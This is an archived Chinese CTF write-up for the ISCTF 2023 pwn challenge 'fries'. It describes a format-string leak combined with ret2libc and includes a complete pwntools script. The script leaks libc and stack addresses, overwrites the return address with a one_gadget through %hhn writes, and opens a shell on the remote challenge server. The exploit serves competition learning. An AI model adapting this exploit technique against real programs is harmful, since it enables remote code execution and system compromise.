---
title: isctf2023 - fries
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/12/04/fries
published_at: '2023-12-04'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:379b9e118ebad9cadee1b725517cf2399448a68b0b8a540fc24093517f584ece
---

> **原文标题**：isctf2023 - fries
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/12/04/fries>
> **发布日期**：2023-12-04 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

保护全开
ghidra分析为64位程序

## 解题思路

这道题考察格式化字符串+ret2libc，共有8次机会，可以先leak栈地址和libc地址，
再把返回地址写成打开shell，此处使用one_gadget可以只利用一次返回完成攻击

本地能过的脚本，远端换了多少ogg就是不行，最后发现是栈上内容不一样！
下次还是先patchelf把libc打成目标的再本地调试吧（一开始偷懒，本地没patch）

## EXPLOIT

```iseeu
from pwn import *

def payload(lo):
    global sh
    if lo:
        sh = process('./fries')
        if lo & 0b10:
            gdb.attach(sh, gdbscript='b *$rebase(0x1300)')
    else:
        sh = remote('43.249.195.138', 21942)
    oneGadgetOffset = 0xebc85
    libc = ELF('./libc.so.6')

    # payload 1, enter adventure()
    sh.sendline(b'fries\0')

    # payload 2, leak libc and stackAddr
    sh.recvuntil(b'pier\n')
    sh.sendline(b'%15$p%24$p')

    libcBase = int(sh.recv(14), 16) - libc.symbols['_IO_2_1_stdout_']
    ogg = libcBase + oneGadgetOffset
    stackRet = int(sh.recv(14), 16) - 0x48

    # payload 3 ~ 8, make one_gadget on retAddr
    mask = 0xff
    for i in range(6):
        sh.recvuntil(b'pier\n')
        count = (ogg & mask) >> 8 * i
        sh.sendline(f'%{count}c%10$hhn'.ljust(16).encode() + p64(stackRet + i))
        mask <<= 8

    # payload 9, discard remaining 1 read
    sh.recvuntil(b'pier\n')
    sh.sendline(b'just for fun\0')

    sh.interactive()
```

Done.
